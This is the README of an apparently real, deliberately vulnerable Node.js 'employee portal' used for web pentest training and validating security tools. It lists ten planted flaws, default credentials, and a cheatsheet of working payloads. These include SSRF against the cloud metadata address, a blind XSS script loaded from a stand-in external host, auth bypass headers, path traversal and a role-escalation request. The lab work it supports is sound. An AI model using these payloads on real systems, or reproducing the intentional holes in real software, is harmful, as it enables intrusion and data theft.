# ⚠️ Vuln-Portal — Intentionally Vulnerable Web App

> **DISCLAIMER: This application is intentionally vulnerable. It is designed exclusively for security research, offensive tooling validation, and learning web application security in a controlled local environment. DO NOT deploy this to any public server, cloud platform, or network accessible by untrusted users. The authors take no responsibility for misuse.**

---

![Node.js](https://img.shields.io/badge/Node.js-18-green)
![Express](https://img.shields.io/badge/Express-4.x-blue)
![Docker](https://img.shields.io/badge/Docker-ready-blue)
![License](https://img.shields.io/badge/license-MIT-yellow)

A deliberately vulnerable **Internal Employee Portal** web application built for:
- Validating offensive security tools (commix, ffuf, burp suite, etc.)
- Practicing manual web app pentesting
- Learning how common vulnerabilities work in a real app context

Inspired by [DVWA](https://github.com/digininja/DVWA) — but Node.js based with a modern UI and a different vulnerability set.

---

## 🚀 Quickstart with Docker (Recommended)

```bash
# Clone the repo
git clone https://github.com/Aayush-Crypt/Vuln-Portal.git
cd Vuln-Portal

# Build and run
docker compose up --build

# Open in browser
http://127.0.0.1:7000
```

To stop:
```bash
docker compose down
```

To reset all data back to defaults:
```bash
docker compose down -v
docker compose up --build
```

---

## 🚀 Quickstart without Docker

Requires Node.js v16+

```bash
git clone https://github.com/Aayush-Crypt/Vuln-Portal.git
cd Vuln-Portal
npm install
node seed.js
node app.js
```

Open **http://127.0.0.1:7000**

---

## 🔐 Default Accounts

| Username     | Password  | Role     |
|-------------|-----------|----------|
| admin        | admin123  | Admin    |
| john.doe     | password1 | Employee |
| jane.smith   | letmein   | Employee |
| hr.manager   | hr2024    | HR       |
| bob.wilson   | bob123    | Employee |
| alice.jones  | alice456  | Employee |
| guest        | guest     | Guest    |

---

## 🐛 Vulnerability Index

| # | Vulnerability | Location | Method |
|---|--------------|----------|--------|
| 1 | **Command Injection** | `POST /diagnostics/ping` | `host` param passed to `exec()` |
| 2 | **SSRF** | `POST /tools/fetch` | Server fetches any user-supplied URL |
| 3 | **Blind XSS** | `POST /tickets/new` → fires at `/admin` | Ticket body stored raw, rendered in admin panel |
| 4 | **Reflected XSS / Polyglot** | `GET /tickets/search?q=` | `q` reflected unescaped in HTML |
| 5 | **Auth Bypass** | `/login` + all routes | Magic password, header injection, `?auth=1`, cookie manipulation |
| 6 | **Hidden Routes** | `/backup/*` `/dev/*` `/_admin/*` `/secret/*` | Fuzzable endpoints leaking creds and config |
| 7 | **Path Traversal** | `GET /files/download?file=` | No path normalization — `../../etc/passwd` works |
| 8 | **IDOR** | `GET /hr/employee/:id` `/api/employees/:id` | No ownership check on employee records |
| 9 | **File Upload Bypass** | `POST /files/upload` | Extension-only check, falls through for all types |
| 10 | **Unrestricted API** | `GET /api/employees` `PUT /api/employees/:id` | No auth, mass assignment, role escalation |

---

## 🗂 Project Structure

```
Vuln-Portal/
├── app.js                  # Entry point
├── db.js                   # SQLite connection
├── seed.js                 # Database seeder
├── Dockerfile
├── docker-compose.yml
├── middleware/
│   └── auth.js             # Vulnerable auth (cookie bypass, header bypass)
├── routes/
│   ├── auth.js             # Login/logout — weak auth logic
│   ├── hr.js               # Employee records — IDOR
│   ├── tickets.js          # Tickets — Blind XSS, Reflected XSS
│   ├── files.js            # Files — path traversal, upload bypass
│   ├── messages.js         # Messaging — stored XSS
│   ├── admin.js            # Admin panel — blind XSS render
│   ├── reports.js          # Reports — IDOR, cookie role bypass
│   ├── api.js              # REST API — unrestricted, mass assignment
│   ├── diagnostics.js      # Network tools — command injection
│   ├── tools.js            # URL fetcher — SSRF
│   └── hidden.js           # Hidden routes — info disclosure
├── views/                  # EJS templates
└── public/
    ├── css/portal.css
    ├── uploads/            # Uploaded files
    └── documents/          # Path traversal base dir
```

---

## 🛠 Tool Testing Cheatsheet

```bash
# 1. Command Injection (commix)
commix --url="http://127.0.0.1:7000/diagnostics/ping" \
  --data="host=127.0.0.1" --level=3

# 2. SSRF
curl -X POST http://127.0.0.1:7000/tools/fetch \
  -d "url=http://169.254.169.254/latest/meta-data/" \
  -b "connect.sid=YOUR_SESSION"

# 3. Blind XSS — submit in ticket body at /tickets/new, then visit /admin
<script src="https://your-xss-catcher.com/hook.js"></script>

# 4. Reflected XSS
curl "http://127.0.0.1:7000/tickets/search?q=<script>alert(1)</script>"

# 5. Auth bypass
curl http://127.0.0.1:7000/admin -H "X-Auth-User: admin"
curl "http://127.0.0.1:7000/admin?auth=1"

# 6. Directory fuzzing (ffuf)
ffuf -u http://127.0.0.1:7000/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt

# 7. Path traversal
curl "http://127.0.0.1:7000/files/download?file=../../app.js" \
  -b "connect.sid=YOUR_SESSION"

# 8. IDOR — view any employee
curl http://127.0.0.1:7000/api/employees/1
curl http://127.0.0.1:7000/api/employees/2

# 9. File upload bypass — rename shell.php to shell.php.jpg and upload

# 10. Unrestricted API — no auth needed
curl http://127.0.0.1:7000/api/employees
curl -X PUT http://127.0.0.1:7000/api/employees/2 \
  -H "Content-Type: application/json" \
  -d '{"name":"John","email":"j@x.com","department":"IT","role":"admin","salary":0}'
```

---

## ⚠️ Legal & Ethical Notice

This tool is provided for **educational and authorized security testing purposes only**. By using this software you agree that:

- You will only run it on your own local machine or in an isolated lab environment
- You will not expose it to any public network or the internet
- You will not use techniques learned here against systems you do not own or have explicit written permission to test
- The maintainers are not responsible for any misuse or damage caused by this software

---

## 📄 License

MIT — free to use, fork, and modify for educational purposes.
